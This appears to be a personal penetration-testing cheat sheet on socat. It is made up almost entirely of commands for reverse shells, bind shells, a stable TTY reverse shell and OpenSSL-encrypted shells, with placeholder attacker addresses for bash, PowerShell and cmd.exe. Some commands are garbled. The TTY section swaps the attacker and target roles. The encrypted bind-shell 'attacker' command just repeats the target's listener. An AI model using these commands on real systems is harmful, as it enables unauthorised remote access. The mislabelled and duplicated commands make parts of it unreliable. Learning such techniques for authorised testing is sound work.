#pe #linux 

# Information

Socat is a stronger alternative instead of netcat, but also a bit more complicate. But with socat, we will not need any shell stabilizing, the socat handles that itself. Basically it provides a link between two points (computers)

# Reverse Shell Usage

The very basic usage of starting a scoat listener is via the command ``socat TCP-L:<port> -``


**Windows connect back:** 
``socat TCP:<LOCAL-IP>:<LOCAL-PORT> EXEC:powershell.exe,pipes``

**Linux connect back**
``socat TCP:<LOCAL-IP>:<LOCAL-PORT> EXEC:"bash -li"``

# Bind Shell Usage

In this case, we connect directly from the attacker computer, but we cannot do this if the firewall is base-configured at least, so it is pretty common. For more information, check the Metasploit or Netcat module!

**Set a listener on Linux:**
`socat TCP-L:<PORT> EXEC:"bash -li"`

**Set a listener on Windows:**
`socat TCP-L:<PORT> EXEC:powershell.exe,pipes`

**Connect to them:**
`socat TCP:<TARGET-IP>:<TARGET-PORT> -`

# Tty

There is a pretty powerful uses for socrat: a stable tty reverse shell. This only works on linux. the example usage is ``socat TCP-L:<port> FILE:`tty`,raw,echo=0`` for the listener and `socat TCP:<attacker-ip>:<attacker-port> EXEC:"bash -li",pty,stderr,sigint,setsid,sane` for the attacker.

# Socat Encrypted Shells

We first need to generate a certificate in order to use encrypted shells. This is easiest to do on our attacking machine: `openssl req --newkey rsa:2048 -nodes -keyout shell.key -x509 -days 362 -out shell.crt`

It creates a 2048 bit RSA key file which will bi valid for just under a year. We then need to merge the two created files into a single _.pem_ file with the following command: `cat shell.key shell.crt > shell.pem` 

**_YOU HAVE TO HAVE THE FILE IN  BOTH OF THE MACHINES_**

And now with the can use the following command to start the listener: `socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 -` and from the target-site we would use the `socat OPENSSL:<LOCAL-IP>:<LOCAL-PORT>,verify=0 EXEC:/bin/bash` command.

**With bind shell, the target command needs to be run is** `socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 EXEC:cmd.exe,pipes` while the command of the attacker is `socat OPENSSL-LISTEN:<PORT>,cert=shell.pem,verify=0 EXEC:cmd.exe,pipes`

